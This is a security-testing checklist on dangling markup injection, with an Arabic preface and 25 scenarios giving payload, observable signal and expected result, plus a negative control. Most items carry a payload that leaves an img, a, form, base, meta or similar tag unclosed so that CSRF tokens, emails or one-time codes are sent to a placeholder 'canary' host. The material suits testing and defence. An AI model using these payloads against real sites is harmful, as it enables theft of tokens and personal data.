# Dangling markup injection

> سيناريوهات مجرّدة: **الموقف · الإشارة · النتيجة المتوقعة**. الفكرة: الحقن
> يترك وسمًا غير مغلق فيبتلع ما بعده (توكن، نص، فورم) ويرسله لمصدر خارجي.

1. **Unclosed img src.** The reflection lands in the body; `"><img src='//canary/` opens a tag with an unterminated attribute. Signal: the rest of the page becomes part of the `src` value in the parsed DOM. Expected: the browser requests the canary with the swallowed text.
2. **Unclosed `a href`.** `"><a href='//canary?` swallows following markup into the link. Signal: the DOM shows the following elements as text. Expected: the URL is requested when the link is clicked or prefetched.
3. **Unclosed `form action`.** `"><form action='//canary` captures the next inputs. Signal: subsequent inputs become children of the form. Expected: the form submits to the canary when the user presses enter.
4. **Unclosed `base href`.** `"><base href='//canary/` re-points every relative URL. Signal: resource requests go to the canary host. Expected: asset theft and script loading from the canary.
5. **Attribute without quotes.** The sink is `class=term`. `x><img src=//canary/` closes the tag without needing a quote. Signal: the tag is parsed. Expected: the request fires.
6. **Single-quoted attribute.** `'><img src='//canary/`. Signal: the single quote is raw. Expected: same.
7. **`<meta http-equiv=refresh>` injection.** `"><meta http-equiv=refresh content='0;url=//canary?` swallows the rest into the URL. Signal: a meta refresh with a growing content value. Expected: navigation to the canary with page text.
8. **`<link rel=stylesheet>` injection.** `"><link rel=stylesheet href='//canary?` — the rest of the page becomes part of the href. Signal: a stylesheet request with page text. Expected: exfiltration through CSS fetch.
9. **`<video poster>` injection.** `"><video poster='//canary?` swallows following content. Signal: a poster request. Expected: exfiltration without script.
10. **`<table background>` injection.** `"><table background='//canary?` — legacy but still parsed. Signal: the attribute swallows. Expected: request with text.
11. **Comment-start swallow.** `<!--` without `-->` comments out the rest. Signal: the following markup disappears from the DOM. Expected: layout/UI break, and a hidden-region clickjacking setup.
12. **CDATA swallow in SVG.** `<svg><![CDATA[` left open. Signal: the following markup becomes text inside the SVG. Expected: hidden content and broken rendering.
13. **`<textarea>` swallow.** `<textarea>` without a closing tag consumes the rest as text. Signal: the page's remaining HTML renders as literal text. Expected: the hidden text can include a token the attacker later reads via a crafted follow-up.
14. **`<title>` swallow.** Same with `<title>`. Signal: the tab title becomes the rest of the page. Expected: leak of the first line, plus a broken page.
15. **`<xmp>`/`<plaintext>` swallow.** Legacy tags that disable parsing. Signal: the rest of the document is raw text. Expected: full-page text capture if the attacker can read it back.
16. **Unclosed `<iframe srcdoc`.** `"><iframe srcdoc='` swallows the following HTML into the frame. Signal: the frame renders page content. Expected: the attacker controls the frame contents.
17. **Attribute break inside a `<script>` block.** `</script><img src='//canary/` — the closing tag ends the script, the img swallows. Signal: the script block terminates early. Expected: request with the swallowed code as text.
18. **Swallow a CSRF token.** The payload is placed before a form; the unclosed tag consumes the hidden token input. Signal: the token becomes part of the `src`/`href`. Expected: the token leaves the page in a request.
19. **Swallow an email address.** The page shows the user's email after the sink. Signal: the address is inside the swallowed region. Expected: exfiltration without JS.
20. **Swallow a one-time code.** A page prints a code after the reflected parameter. Signal: the code is inside the swallowed attribute. Expected: the code leaves in a request; the attacker redeems it.
21. **CSP does not stop it.** `img-src *` or no CSP at all. Signal: the request is allowed. Expected: exfiltration works even with `script-src 'none'`.
22. **Referrer policy widens the leak.** `Referrer-Policy: unsafe-url`. Signal: the full URL (with swallowed text) goes to third parties. Expected: leak even without a request to the canary.
23. **Reflected in a JSON error rendered as HTML.** The error template writes the raw parameter. Signal: the tag is parsed in the error page. Expected: the swallow works on an error path.
24. **Stored variant.** The payload is saved in a profile field rendered before a token. Signal: every view of the page leaks the token. Expected: persistent exfiltration.
25. **Negative control.** The same payload comes back HTML-encoded (`&lt;img`). Signal: no tag is created in the DOM. Expected: no finding.
